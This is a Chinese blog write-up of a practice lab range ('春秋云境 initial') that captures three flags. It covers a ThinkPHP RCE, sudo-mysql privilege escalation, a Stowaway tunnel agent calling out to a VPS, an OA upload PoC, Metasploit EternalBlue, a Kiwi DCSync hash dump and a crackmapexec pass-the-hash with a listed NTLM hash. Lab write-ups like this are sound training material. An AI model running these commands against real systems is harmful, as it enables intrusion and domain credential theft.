---
title: "春秋云境——initial"
date: 2025-07-23 18:09:02
category: "内网渗透"
tags: ["春秋云境", "ThinkPHP", "信呼OA", "MS17-010", "DCSync"]
description: "春秋云境 initial 靶场渗透复现：ThinkPHP 5.0.23 RCE、sudo mysql 提权、Stowaway 内网穿透、信呼 OA 任意文件上传、永恒之蓝与 Kiwi DCSync 哈希传递拿下域控。"
---

# flag01（外网）  
fscan扫描目录  
发现存在thinkphp漏洞  
``` bash
sudo ./fscan -h 39.99.144.204
[sudo] kali 的密码：

   ___                              _    
  / _ \     ___  ___ _ __ __ _  ___| | __ 
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <    
\____/     |___/\___|_|  \__,_|\___|_|\_\   
                     fscan version: 1.8.4
start infoscan
39.99.144.204:22 open
39.99.144.204:80 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.99.144.204      code:200 len:5578   title:Bootstrap Material Admin
[+] PocScan http://39.99.144.204 poc-yaml-thinkphp5023-method-rce poc1
已完成 2/2
[*] 扫描结束,耗时: 41.921807232s
```
直接上工具，接着用蚁剑连接  
`sudo -l` 发现我们有mysql的权限  
``` bash
(www-data:/var/www/html) $ sudo -l
Matching Defaults entries for www-data on ubuntu-web01:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
User www-data may run the following commands on ubuntu-web01:
    (root) NOPASSWD: /usr/bin/mysql
```
考虑使用`mysql -e`进行提权  
[sudo mysql 提权方式](https://www.huangmj.com/17116743651246.html#36-sudo-mysql)
``` bash
(www-data:/var/www/html) $ sudo mysql -e '\! find / -name flag*'
(www-data:/var/www/html) $ sudo mysql -e '\! cat /root/flag/flag01.txt'
 ██     ██ ██     ██       ███████   ███████       ██     ████     ██   ████████ 
░░██   ██ ░██    ████     ██░░░░░██ ░██░░░░██     ████   ░██░██   ░██  ██░░░░░░██
 ░░██ ██  ░██   ██░░██   ██     ░░██░██   ░██    ██░░██  ░██░░██  ░██ ██      ░░ 
  ░░███   ░██  ██  ░░██ ░██      ░██░███████    ██  ░░██ ░██ ░░██ ░██░██         
   ██░██  ░██ ██████████░██      ░██░██░░░██   ██████████░██  ░░██░██░██    █████
  ██ ░░██ ░██░██░░░░░░██░░██     ██ ░██  ░░██ ░██░░░░░░██░██   ░░████░░██  ░░░░██
 ██   ░░██░██░██     ░██ ░░███████  ░██   ░░██░██     ░██░██    ░░███ ░░████████ 
░░     ░░ ░░ ░░      ░░   ░░░░░░░   ░░     ░░ ░░      ░░ ░░      ░░░   ░░░░░░░░  
Congratulations!!! You found the first flag, the next flag may be in a server in the internal network.
flag01: flag{60b53231-
```
轻松拿到  **flag** 的第一部分。

# flag02（内网）
内网穿透：
这里使用stoaway作为内网穿透工具  
vps监听  
`./linux_x64_admin -l 2333`  
靶机上传  linux_x64_agent  
``` bash
(www-data:/var/www/html) $ chmod 777 linux_x64_agent
(www-data:/var/www/html) $ sudo mysql -e '\! ./linux_x64_agent -c ip:2333'
```
vps  
``` bash
(admin) >> use 0
(node 0) >> socks 2333
[*] Trying to listen on 0.0.0.0:2333......
[*] Waiting for agent's response......
[*] Socks start successfully!

```
这里可以输出shell获得一个交互式shell  
此时其实可以发现vps是root权限了  
我们传个fscan扫一下内网ip，扫描结果如下：
``` bash
[*] NetBios 172.22.1.21     XIAORANG-WIN7.xiaorang.lab          Windows Server 2008 R2 Enterprise 7601 Service Pack 1
[*] NetBios 172.22.1.18     XIAORANG-OA01.xiaorang.lab          Windows Server 2012 R2 Datacenter 9600
[*] NetBios 172.22.1.2      [+] DC:DC01.xiaorang.lab             Windows Server 2016 Datacenter 14393
[*] WebTitle http://172.22.1.15        code:200 len:5578   title:Bootstrap Material Admin
[*] OsInfo 172.22.1.2   (Windows Server 2016 Datacenter 14393)
[*] WebTitle http://172.22.1.18        code:302 len:0      title:None 跳转url: http://172.22.1.18?m=login
[+] MS17-010 172.22.1.21        (Windows Server 2008 R2 Enterprise 7601 Service Pack 1)
[*] WebTitle http://172.22.1.18?m=login code:200 len:4012   title:信呼协同办公系统
[+] PocScan http://172.22.1.15 poc-yaml-thinkphp5023-method-rce poc1
```
可以得到以下信息：  
172.22.1.2  为DC域控  
172.22.1.21 存在 **MS17-010** 漏洞  
172.22.1.18 是一个信呼协同办公系统，可能存在漏洞  
考虑先打信呼  
这边我考虑用Proxifier配置 vm 的全局代理  
网上搜索一下信呼OA漏洞  
可以找到现成poc 直接打就行  
[信呼OA漏洞](https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%BF%A1%E5%91%BCOA%20qcloudCosAction.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md)  
然后用蚁剑连接，记得配置代理  
![alt text](/images/image1.png)
然后我们找一下flag  
``` bash
C:\phpStudy\PHPTutorial\WWW\upload\2025-07> cd /

C:\> dir /s /b flag*
C:\Program Files (x86)\Alibaba\Aegis\PythonLoader\third_party\pymysql\constants\FLAG.py
C:\Users\Administrator\flag
C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\Recent\flag.lnk
C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\Recent\flag02.txt.lnk
C:\Users\Administrator\flag\flag02.txt
 
C:\> type C:\Users\Administrator\flag\flag02.txt
 ___    ___ ___  ________  ________  ________  ________  ________   ________     
|\  \  /  /|\  \|\   __  \|\   __  \|\   __  \|\   __  \|\   ___  \|\   ____\    
\ \  \/  / | \  \ \  \|\  \ \  \|\  \ \  \|\  \ \  \|\  \ \  \\ \  \ \  \___|    
 \ \    / / \ \  \ \   __  \ \  \\\  \ \   _  _\ \   __  \ \  \\ \  \ \  \  ___  
  /     \/   \ \  \ \  \ \  \ \  \\\  \ \  \\  \\ \  \ \  \ \  \\ \  \ \  \|\  \ 
 /  /\   \    \ \__\ \__\ \__\ \_______\ \__\\ _\\ \__\ \__\ \__\\ \__\ \_______\
/__/ /\ __\    \|__|\|__|\|__|\|_______|\|__|\|__|\|__|\|__|\|__| \|__|\|_______|
|__|/ \|__|                                                                      
flag02: 2ce3-4813-87d4-
Awesome! ! ! You found the second flag, now you can attack the domain controller. 
```
# flag03（内网横向移动）
由于我用Proxifier配置了 vm 的全局代理，kali 的代理不需要额外配置了。  
kali 运行：  
``` bash
msfconsole
search MS17-010
use exploit/windows/smb/ms17_010_eternalblue
set payload windows/x64/meterpreter/bind_tcp_uuid
set RHOSTS 172.22.1.21
exploit
```
等待成功连接后，查看一下我们的权限：
``` bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```
我们已经是system权限了，可以考虑搜集域内用户信息。  
使用 **kiwi** 模块  
``` bash
load kiwi
kiwi_cmd lsadump::dcsync /domain:xiaorang.lab /all /csv
```
解释一下代码：  
|参数|含义|
|---|---|
|`/domain:xiaorang.lab`|指定目标域的域名（示例为`xiaorang.lab`），用于定位 AD 域环境。|
|`/all`|表示获取域内**所有对象**的信息，包括用户账号、组、计算机账户等。|
|`/csv`|将结果以 CSV 格式导出，便于后续分析或存储（CSV 是逗号分隔值文件格式）。|

接着使用 **crackmapexec** 来进行哈希传递登录并执行命令
``` bash
crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```
成功得到flag03：`flag03: e8f88d0d43d6}`
